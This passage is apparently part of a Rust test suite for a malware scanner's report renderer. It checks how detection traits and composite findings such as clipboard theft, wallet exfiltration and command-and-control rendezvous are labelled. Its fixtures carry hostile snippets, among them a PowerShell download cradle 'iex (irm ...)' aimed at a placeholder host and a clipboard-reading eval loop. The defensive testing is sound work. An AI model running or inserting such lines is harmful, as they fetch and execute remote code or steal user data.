            finding_with(a, Criticality::Hostile),
            finding_with(b, Criticality::Suspicious),
        ],
        vec![line],
    );
    let tiny = render(&report_with_files(vec![file]));
    assert!(tiny.contains(&format!("# H 1:1 {a}")), "{tiny}");
    assert!(tiny.contains(&format!("# S 1:19 {b}")), "{tiny}");
    assert_eq!(
        tiny.matches(&format!("({b})")).count(),
        1,
        "shown once, not rostered again: {tiny}"
    );
}

/// A hostile composite over component legs that share a line with a
/// stronger note: both legs are announced on that line, and nothing names
/// the composite.
#[test]
fn tiny_shows_component_legs_of_a_withheld_composite() {
    let strong = "micro/exec::eval-call";
    let (a, b) = ("micro/io::read-clipboard", "micro/time::set-interval");
    let comp = "objectives/steal::clipboard-poll-exfil";
    let composite = Finding {
        trait_refs: vec![a.into(), b.into()],
        ..finding_with(comp, Criticality::Hostile)
    };
    let mut line = ctx_line(
        3,
        "setInterval(()=>eval(navigator.clipboard.readText()))\n",
        None,
    );
    line.notes = vec![
        ctx_note(strong, Criticality::Notable, line.line.loc + 16), // `eval`
        ctx_note(a, Criticality::Component, line.line.loc + 41),    // `readText`
        ctx_note(b, Criticality::Component, line.line.loc),
    ];
    let file = src_file(
        0,
        "bg.js",
        50,
        vec![
            finding_with(strong, Criticality::Notable),
            finding_with(a, Criticality::Component),
            finding_with(b, Criticality::Component),
            composite,
        ],
        vec![line],
    );
    let tiny = render(&report_with_files(vec![file]));
    assert!(tiny.contains(&format!("# N 3:17 {strong}")), "{tiny}");
    assert!(tiny.contains(&format!("# C 3:42 {a}")), "{tiny}");
    assert!(tiny.contains(&format!("# C 3:1 {b}")), "{tiny}");
    assert!(!tiny.contains(comp) && !tiny.contains("# H"), "{tiny}");
}

/// Legs resolve through a nested composite to its atoms; neither
/// composite's id reaches the render.
#[test]
fn tiny_resolves_nested_composites_to_their_atoms() {
    let top = "objectives/exfil::wallet-exfil";
    let mid = "micro/ui::credential-surface";
    let (label, post) = ("micro/ui::mnemonic-label", "micro/http::post");
    let file = src_file(
        0,
        "x.js",
        50,
        vec![
            Finding {
                trait_refs: vec![mid.into(), post.into()],
                ..finding_with(top, Criticality::Hostile)
            },
            Finding {
                trait_refs: vec![label.into()],
                ..finding_with(mid, Criticality::Notable)
            },
            finding_with(label, Criticality::Component),
            finding_with(post, Criticality::Baseline),
        ],
        vec![
            ctx_line(
                1,
                "showMnemonic()",
                Some(ctx_note(label, Criticality::Component, 1)),
            ),
            ctx_line(
                3,
                "post(url)",
                Some(ctx_note(post, Criticality::Baseline, 3)),
            ),
        ],
    );
    let tiny = render(&report_with_files(vec![file]));
    assert!(tiny.contains(&format!("({label})")), "{tiny}");
    assert!(tiny.contains(&format!("({post})")), "{tiny}");
    assert!(!tiny.contains(top) && !tiny.contains(mid), "{tiny}");
}

/// An archive-scope composite pools legs from two members: each leg
/// renders in the member it matched in, not on the container.
#[test]
fn tiny_places_cross_member_legs_in_their_members() {
    let comp = "objectives/exfil::form-to-http";
    let (form, send) = ("micro/ui::form-input", "micro/http::fetch-post");
    let mut root = src_file(
        0,
        "/s/ext.zip",
        90,
        vec![
            Finding {
                trait_refs: vec![form.into(), send.into()],
                ..finding_with(comp, Criticality::Hostile)
            },
            // The container's inherited copies of its members' legs.
            Finding {
                src: Some(1),
                ..finding_with(form, Criticality::Component)
            },
            Finding {
                src: Some(2),
                ..finding_with(send, Criticality::Component)
            },
        ],
        vec![],
    );
    root.file_type = "zip".to_string();
    root.composite_sources.insert(
        comp.to_string(),
        serde_json::from_value(serde_json::json!([{"file": 1}, {"file": 2}]))
            .expect("composite sources"),
    );
    let member = |id: u32, name: &str, leg: &str| {
        let mut m = src_file(
            id,
            &format!("/s/ext.zip!!{name}"),
            10,
            vec![finding_with(leg, Criticality::Component)],
            vec![ctx_line(
                1,
                "handle(input)",
                Some(ctx_note(leg, Criticality::Component, 1)),
            )],
        );
        m.depth = 1;
        m.parent_id = Some(0);
        m
    };
    let files = vec![root, member(1, "login.js", form), member(2, "app.js", send)];
    let tiny = render(&report_with_files(files));
    // A member's block: from its header to the next file header.
    let block = |name: &str| {
        let rest = tiny
            .find(&format!("ext.zip/{name}\t"))
            .and_then(|start| tiny.get(start..))
            .unwrap_or("");
        let end = rest
            .get(1..)
            .and_then(|r| r.find("ext.zip/"))
            .map_or(rest.len(), |i| i + 1);
        rest.get(..end).unwrap_or("").to_string()
    };
    assert!(block("login.js").contains(&format!("({form})")), "{tiny}");
    assert!(block("app.js").contains(&format!("({send})")), "{tiny}");
    assert!(!tiny.contains(comp), "{tiny}");
}

/// A composite's note covers the one leg it was anchored on. Its other legs
/// match elsewhere, so handing them the note would label a line with a trait
/// that is not its evidence. With no window of their own they have no code
/// to sit beside, so the view does not list them at all.
#[test]
fn tiny_relabel_hands_a_composite_note_only_to_legs_it_covers() {
    let a = "micro/tunnel::quick-service";
    let b = "micro/paste::shz-al";
    let comp = "objectives/c2::tunnel-address-paste-rendezvous";
    let leg = |id: &str, off: u64, value: &str| Finding {
        evidence: vec![Evidence::new("string", "", value).with_offset(off)],
        ..finding_with(id, Criticality::Notable)
    };
    let composite = Finding {
        trait_refs: vec![a.into(), b.into()],
        ..finding_with(comp, Criticality::Suspicious)
    };
    let file = src_file(
        0,
        "agent.py",
        50,
        vec![
            leg(a, 12 * LINE_BYTES, "trycloudflare"),
            leg(b, 900, "shz.al"),
            composite,
        ],
        vec![ctx_line(
            12,
            "QUICK_SERVICE = 'https://api.trycloudflare.com'\n",
            Some(ctx_note(comp, Criticality::Suspicious, 12)),
        )],
    );
    let tiny = render(&report_with_files(vec![file]));
    assert!(
        tiny.contains(&format!("# N 12:1 {a}")),
        "the covered leg takes the note: {tiny}"
    );
    assert!(
        !tiny.contains(&format!("12:1 {b}")),
        "the uncovered leg is not labeled onto the anchor line: {tiny}"
    );
    assert!(
        !tiny.contains(b),
        "an uncovered leg with no window renders no bare note: {tiny}"
    );
    assert!(
        !tiny.contains("rendezvous"),
        "the composite stays withheld: {tiny}"
    );
}

/// Each leg of a withheld composite labels the line at its own column:
/// notes come from the final findings, so a leg with its own span is never
/// left unnamed under the composite's note.
#[test]
fn tiny_labels_each_leg_of_a_withheld_composite_at_its_own_column() {
    let a = "micro/ps::iex";
    let b = "micro/ps::irm-alias";
    let comp = "objectives/exec::download-cradle";
    let leg = |id: &str, off: u64, value: &str| Finding {
        evidence: vec![Evidence::new("string", "", value).with_offset(off)],
        ..finding_with(id, Criticality::Notable)
    };
    let composite = Finding {
        trait_refs: vec![a.into(), b.into()],
        ..finding_with(comp, Criticality::Suspicious)
    };
    // One drawn line holds both legs; the composite's note covers only A.
    let file = src_file(
        0,
        "sample.ps1",
        50,
        vec![leg(a, 0, "iex"), leg(b, 5, "irm"), composite],
        vec![ctx_line(
            0,
            "iex (irm https://h.example/p)\n",
            Some(ctx_note(comp, Criticality::Suspicious, 0)),
        )],
    );
    let tiny = render(&report_with_files(vec![file]));
    assert!(
        tiny.contains("irm https://h.example/p"),
        "line drawn: {tiny}"
    );
    assert!(
        tiny.contains(&format!("0:1 {a}")),
        "A labels the line: {tiny}"
    );
    assert!(
        tiny.contains(&format!("0:6 {b}")),
        "B labels its own column: {tiny}"
    );
    assert!(!tiny.contains(comp), "{tiny}");
}

/// Composite backing propagates through nested composites: an atom two
/// composites deep takes the outer composite's criticality, and each
/// composite counts once.
#[test]
fn withheld_composite_support_propagates_through_nested_composites() {
    let outer = Finding {
        trait_refs: vec!["objectives/inner".into()],
        ..finding_with("objectives/outer", Criticality::Hostile)
    };
    let inner = Finding {
        trait_refs: vec!["micro/atom".into()],
        ..finding_with("objectives/inner", Criticality::Suspicious)
    };
    let file = src_file(
        0,
        "a.py",
        50,
        vec![
            outer,
            inner,
            finding_with("micro/atom", Criticality::Notable),
        ],
        vec![],
    );
    let got = withheld_composite_support(&file, &HashSet::new());
    let hostile = Criticality::Hostile.rank();
    assert_eq!(
        got.get("micro/atom"),
        Some(&CompositeSupport {
            rank: hostile,
            composites: 2
        })
    );
    assert_eq!(
        got.get("objectives/inner"),
        Some(&CompositeSupport {
            rank: hostile,
            composites: 1
        })
    );
    assert_eq!(got.get("objectives/outer"), None);
}

/// A trait's family is its namespace plus the next segments; a shorter path
/// is its own family.
#[test]
fn trait_family_takes_segments_below_the_namespace() {
    let id = "objectives/command-and-control/infrastructure/paste::shz-al";
    assert_eq!(
        trait_family(id, 2),
        "objectives/command-and-control/infrastructure"
    );
    assert_eq!(
        trait_family(id, 3),
        "objectives/command-and-control/infrastructure/paste"
    );
    assert_eq!(trait_family("t/one", 3), "t/one");
}

// ---------------------------------------------------------------------------
// Window picks
// ---------------------------------------------------------------------------
